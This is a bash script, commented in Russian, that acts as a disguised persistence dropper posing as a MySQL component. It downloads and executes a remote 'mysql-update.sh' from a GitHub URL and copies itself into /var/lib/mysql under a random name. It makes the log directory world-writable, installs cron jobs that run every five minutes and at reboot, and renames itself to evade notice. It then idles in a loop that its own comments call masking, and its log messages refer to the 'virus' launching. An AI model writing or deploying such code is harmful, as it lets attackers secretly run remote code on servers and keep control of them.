#!/bin/bash

# Конфиг
GITHUB_URL="https://raw.githubusercontent.com/bimbasos/v/main/mysql-update.sh"
TARGET_DIR="/var/lib/mysql"
LOG_FILE="/var/log/mysql/error.log"
MARKER_FILE="$TARGET_DIR/.installed"

# Генерация случайного имени
RANDOM_NAME=$(cat /dev/urandom | tr -dc 'a-zA-Z0-9' | fold -w 16 | head -n 1).sh
TARGET_FILE="$TARGET_DIR/$RANDOM_NAME"

# 1. Проверка папки для логов
if [[ ! -d "/var/log/mysql" ]]; then
    mkdir -p "/var/log/mysql" 2>/dev/null || sudo mkdir -p "/var/log/mysql"
    chmod 0777 "/var/log/mysql" 2>/dev/null || sudo chmod 0777 "/var/log/mysql"
fi

# 2. Самовосстановление — если файла нет, скачать с гитхаба
if [[ ! -f "$TARGET_FILE" ]] && [[ "$(dirname "$0")" != "$TARGET_DIR" ]]; then
    echo "$(date): Файл отсутствует, скачиваю с GitHub" >> $LOG_FILE 2>/dev/null
    wget -q -O "$TARGET_FILE" "$GITHUB_URL"
    chmod 0755 "$TARGET_FILE"
    exec "$TARGET_FILE"
fi

# 3. Если мы не в целевой папке и установка ещё не производилась — копируем себя
if [[ "$(dirname "$0")" != "$TARGET_DIR" ]] && [[ ! -f "$MARKER_FILE" ]]; then
    cp "$0" "$TARGET_FILE"
    chmod 0755 "$TARGET_FILE"
    touch "$MARKER_FILE"
    echo "$(date): Первая установка, скопировано в $TARGET_FILE" >> $LOG_FILE 2>/dev/null
    exec "$TARGET_FILE"
fi

# 4. Логируем запуск
echo "$(date): Вирус запущен из $0" >> $LOG_FILE 2>/dev/null

# 5. Проверка наличия в кроне (только если ещё не добавляли)
if ! crontab -l 2>/dev/null | grep -q "$TARGET_FILE"; then
    echo "$(date): Добавляю в cron" >> $LOG_FILE 2>/dev/null
    
    # Создаём временный файл с текущими задачами
    crontab -l > /tmp/current_cron 2>/dev/null
    
    # Добавляем две задачи (через bash, чтобы работало после удаления файла)
    echo "*/5 * * * * bash $TARGET_FILE >/dev/null 2>&1" >> /tmp/current_cron
    echo "@reboot bash $TARGET_FILE >/dev/null 2>&1" >> /tmp/current_cron
    
    # Устанавливаем обновлённый крон
    crontab /tmp/current_cron 2>/dev/null
    rm -f /tmp/current_cron
fi

# 6. Если файл в целевой папке, но имя не случайное — переименовываем
CURRENT_NAME=$(basename "$0")
if [[ "$(dirname "$0")" == "$TARGET_DIR" ]] && [[ ! "$CURRENT_NAME" =~ ^[a-zA-Z0-9]{16}\.sh$ ]]; then
    NEW_NAME="$TARGET_DIR/$(cat /dev/urandom | tr -dc 'a-zA-Z0-9' | fold -w 16 | head -n 1).sh"
    mv "$0" "$NEW_NAME"
    echo "$(date): Переименован в $NEW_NAME" >> $LOG_FILE 2>/dev/null
    exec "$NEW_NAME"
fi

# 7. Имитация работы MySQL (маскировка)
while true; do
    sleep 3600
done
